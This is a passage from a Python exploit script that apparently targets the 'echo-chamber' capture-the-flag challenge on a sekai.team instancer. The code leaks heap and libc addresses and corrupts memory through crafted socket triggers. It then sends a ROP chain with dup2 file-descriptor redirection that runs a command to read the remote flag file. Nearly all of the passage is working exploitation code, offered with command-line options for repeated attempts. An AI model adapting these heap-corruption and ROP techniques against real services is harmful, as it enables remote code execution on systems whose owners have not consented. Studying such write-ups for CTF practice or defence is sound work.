            raise RuntimeError("no stack hit in old body")
        if hit_index >= len(hits):
            raise RuntimeError(f"hit index {hit_index} unavailable; only {len(hits)} hits")
        if verbose:
            for idx, (off, ptr) in enumerate(hits[:16]):
                print(f"stack hit[{idx}] body+{off:#x}: ptr={ptr:#x} data_slot={ptr - 0x28E0:#x}", flush=True)
        if debug_pid is not None:
            debug_frames(debug_pid)
        data_slot = hits[hit_index][1] - 0x28E0
        if verbose:
            print(f"source-self data_slot={data_slot:#x} heap={heap_base:#x} libc={libc_base:#x}", flush=True)

        stage = s52.build_source_stage(data_slot)
        source.sendall(stage[len(s52.SRC_MARK):])
        time.sleep(0.05)
        if debug_pid is not None:
            debug_source_state(debug_pid, data_slot, "before source unlink")
        if trigger_mode == "malformed-partial":
            assert trigger is not None
            trigger.sendall(b"\r\n")
            recv_response(trigger, timeout=2.0)
        elif trigger_mode == "malformed-host":
            trigger = malformed_host_trigger(t); socks.append(trigger)
            recv_response(trigger, timeout=2.0)
        elif trigger_mode == "hfirst":
            trigger = short_trigger_hfirst(t); socks.append(trigger); time.sleep(0.05)
            trigger.sendall(b"\r\n")
            recv_until(trigger, b"Try Harder.\n", limit=0x1000)
        elif trigger_mode == "hlast":
            trigger = short_trigger_hlast(t); socks.append(trigger); time.sleep(0.05)
            trigger.sendall(b"\r\n")
            recv_until(trigger, b"Try Harder.\n", limit=0x1000)
        else:
            raise RuntimeError(f"unknown trigger mode {trigger_mode!r}")
        time.sleep(0.1)
        if debug_pid is not None:
            if Path(f"/proc/{debug_pid}").exists():
                debug_source_state(debug_pid, data_slot, "after source unlink")
            else:
                print("after source unlink: process exited", flush=True)
        source.sendall(b"Z")
        time.sleep(0.05)
        rbp = data_slot + 0x20
        saved_rip = rbp + 8
        cmd = b"cat /app/flag.txt flag.txt 2>/dev/null\x00"
        chain_builder = (lambda addr: s52.dup2_sweep_chain(libc_base, [], None, addr)) if sweep_fds else (lambda addr: s52.single_fd_chain(libc_base, [], None, addr, fd))
        chain0 = chain_builder(saved_rip)
        cmd_addr = saved_rip + len(chain0)
        chain = chain_builder(cmd_addr)
        source.sendall(chain + cmd)
        try:
            source.shutdown(socket.SHUT_WR)
        except OSError:
            pass
        return recv_response(source, timeout=8)
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="echo-chamber-47fbe74335db.instancer.sekai.team")
    ap.add_argument("--port", type=int, default=1337)
    ap.add_argument("--no-ssl", action="store_true")
    ap.add_argument("--heap-base", type=lambda x: int(x, 0))
    ap.add_argument("--libc-base", type=lambda x: int(x, 0))
    ap.add_argument("--leak", action="store_true")
    ap.add_argument("--leak-only", action="store_true")
    ap.add_argument("--keep-leak-open", action="store_true")
    ap.add_argument("--restart-after-leak", action="store_true")
    ap.add_argument("--fd", type=int, default=29)
    ap.add_argument("--hit-index", type=int, default=0)
    ap.add_argument("--debug-pid", type=int)
    ap.add_argument("--trigger-mode", choices=["malformed-partial", "malformed-host", "hfirst", "hlast"], default="malformed-partial")
    ap.add_argument("--old-len", type=lambda x: int(x, 0))
    ap.add_argument("--post-p7-burns", type=int, default=8)
    ap.add_argument("--old-source-off", type=lambda x: int(x, 0), default=0x27D0)
    ap.add_argument("--old-victim-off", type=lambda x: int(x, 0), default=0x3B80)
    ap.add_argument("--old-b-delta", type=lambda x: int(x, 0))
    ap.add_argument("--old-mode", choices=["absolute", "partial"], default="absolute")
    ap.add_argument("--old-source-to-victim", type=lambda x: int(x, 0), default=0x70)
    ap.add_argument("--old-p-low16", type=lambda x: int(x, 0))
    ap.add_argument("--preserve-old-span", action="store_true")
    ap.add_argument("--sweep-fds", action="store_true")
    ap.add_argument("--fill-byte", type=lambda x: int(x, 0), default=0x43)
    ap.add_argument("--delay-scale", type=float, default=1.0)
    ap.add_argument("--consume-old-body", action="store_true")
    ap.add_argument("--post-leak-delay", type=float, default=0.0)
    ap.add_argument("--tries", type=int, default=1)
    ap.add_argument("--verbose", action="store_true")
    args = ap.parse_args()
    global FORCE_OLD_BODY_CONSUME
    FORCE_OLD_BODY_CONSUME = args.consume_old_body

    if args.delay_scale != 1.0:
        real_sleep = time.sleep

        def scaled_sleep(seconds: float) -> None:
            real_sleep(seconds * args.delay_scale)

        time.sleep = scaled_sleep  # type: ignore[assignment]

    t = Target(args.host, args.port, not args.no_ssl)
    heap_base = args.heap_base
    libc_base = args.libc_base
    if args.leak:
        heap_base, libc_base = p7_leak_host(t, args.verbose, keep_open=args.keep_leak_open)
        print(f"LEAK heap_base={heap_base:#x} libc_base={libc_base:#x}", flush=True)
        if args.leak_only:
            return 0
        if args.restart_after_leak:
            crash_for_restart(t)
        if args.post_leak_delay:
            time.sleep(args.post_leak_delay)
    if heap_base is None or libc_base is None:
        raise SystemExit("--heap-base/--libc-base required unless --leak succeeds")

    for i in range(args.tries):
        try:
            if args.verbose:
                print(f"try {i+1}/{args.tries}", flush=True)
            out = run_source_self(
                t,
                heap_base,
                libc_base,
                args.fd,
                args.verbose,
                args.hit_index,
                args.debug_pid,
                args.trigger_mode,
                args.leak,
                args.old_len,
                args.preserve_old_span,
                args.sweep_fds,
                args.fill_byte,
                args.post_p7_burns,
                args.old_source_off,
                args.old_victim_off,
                args.old_b_delta,
                args.old_mode,
                args.old_source_to_victim,
                args.old_p_low16,
            )
            sys.stdout.buffer.write(out)
            sys.stdout.buffer.flush()
            if b"SEKAI{" in out:
                return 0
        except Exception as e:
            print(f"try {i+1} failed: {e}", file=sys.stderr, flush=True)
            time.sleep(0.5)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
